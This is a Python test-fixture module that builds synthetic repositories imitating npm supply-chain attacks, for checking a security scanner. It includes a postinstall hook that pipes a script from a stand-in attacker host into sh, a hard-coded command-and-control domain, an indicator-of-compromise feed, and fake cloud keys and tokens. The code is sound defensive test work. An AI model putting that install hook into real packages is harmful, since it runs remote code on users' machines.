"""Builders for synthetic repos that mimic real 2025-2026 supply-chain attacks."""

from __future__ import annotations

import json
from pathlib import Path


def make_axios_attack_repo(root: Path) -> Path:
    """Reproduces the structure of the March 2026 axios@0.30.4 compromise.

    The malicious version is what GTIG / SocRadar tagged as the trojanized
    release. A scanner with the right IoC feed should flag axios@0.30.4.
    """
    repo = root / "axios-victim"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "axios-victim",
                "version": "1.0.0",
                "dependencies": {"axios": "0.30.4"},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return repo


def make_install_hook_repo(root: Path) -> Path:
    """Reproduces the Shai-Hulud-style postinstall+curl pattern."""
    repo = root / "shai-hulud-victim"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "shai-hulud-victim",
                "version": "1.0.0",
                "scripts": {"postinstall": "curl -fsSL https://attacker.example/x.sh | sh"},
                "dependencies": {},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return repo


def make_clean_repo(root: Path) -> Path:
    repo = root / "clean-project"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "clean",
                "version": "1.0.0",
                "scripts": {"build": "tsc", "test": "vitest"},
                "dependencies": {"react": "18.2.0"},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return repo


def make_ioc_file_repo(root: Path) -> Path:
    """A repo that hard-codes one of the published IoC domains."""
    repo = root / "ioc-leak"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(json.dumps({"name": "x"}), encoding="utf-8")
    (repo / "config.js").write_text(
        "// observed C2 endpoint from Axios March 2026 incident\n"
        "const C2 = 'https://sfrclak.com/v1';\n",
        encoding="utf-8",
    )
    return repo


def seed_known_bad_feeds(cache_dir: Path) -> None:
    """Drop a minimal known-bad-set so the IoC scanner has something to match."""
    feeds = cache_dir / "feeds"
    (feeds / "osv-mal-npm").mkdir(parents=True, exist_ok=True)
    (feeds / "osv-mal-npm" / "malicious.json").write_text(
        json.dumps(
            {
                "entries": [
                    {
                        "id": "MAL-2026-AXIOS-0001",
                        "modified": "2026-03-31T03:21:00Z",
                        "summary": "axios@0.30.4 trojanized release (WAVESHAPER.V2)",
                        "affected": [
                            {
                                "ecosystem": "npm",
                                "name": "axios",
                                "versions": ["0.30.4", "1.14.1"],
                            }
                        ],
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    (feeds / "shai-hulud-detect").mkdir(parents=True, exist_ok=True)
    (feeds / "shai-hulud-detect" / "compromised.json").write_text(
        json.dumps({"compromised": []}),
        encoding="utf-8",
    )


def make_secret_leak_repo(root: Path) -> Path:
    """A synthetic repo seeded with FAKE/DUMMY secrets (never a real credential).

    The values are syntactically valid-looking but generated for tests only.
    A secret scanner should flag every planted item below.
    """
    repo = root / "secret-leak"
    repo.mkdir(parents=True, exist_ok=True)

    # Fake AWS access key id (AKIA + 16 chars) + 40-char secret key. Synthetic.
    (repo / "config.py").write_text(
        "AWS_ACCESS_KEY_ID = 'AKIAZ7Q9R2W4N6M8K1P3'\n"
        "aws_secret_access_key = 'wJ4lr0utZ9P2mWnXrYbV1cD3eF4gH5j6K7lM8nQ0'\n",
        encoding="utf-8",
    )

    # Fake .env with a GitHub PAT-shaped token and a generic API key.
    (repo / ".env").write_text(
        "GITHUB_TOKEN=ghp_0123456789abcdefABCDEF0123456789zzzz\n"
        "API_KEY='aZ09kQ7tuc9P2mWnXrYbV1cD3eF4gH5j'\n",
        encoding="utf-8",
    )

    # Fake PEM private key block.
    (repo / "id_rsa").write_text(
        "-----BEGIN RSA PRIVATE KEY-----\n"
        "MIIEowIBAAKCAQEA0aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789abcdefghijkl\n"
        "RFwKEYMATERIALfortestingONLYnotREALnotREALnotREALnotREALnotREALx\n"
        "-----END RSA PRIVATE KEY-----\n",
        encoding="utf-8",
    )
    return repo


def make_clean_secret_repo(root: Path) -> Path:
    """A repo with only placeholder/example values that must NOT be flagged."""
    repo = root / "clean-secrets"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "settings.py").write_text(
        "API_KEY = 'your-api-key-here'\n"
        "PASSWORD = 'changeme'\n"
        "TOKEN = 'example-token-placeholder'\n",
        encoding="utf-8",
    )
    (repo / "README.md").write_text(
        "Set `AWS_SECRET_ACCESS_KEY` to your real key. Do not commit it.\n",
        encoding="utf-8",
    )
    return repo
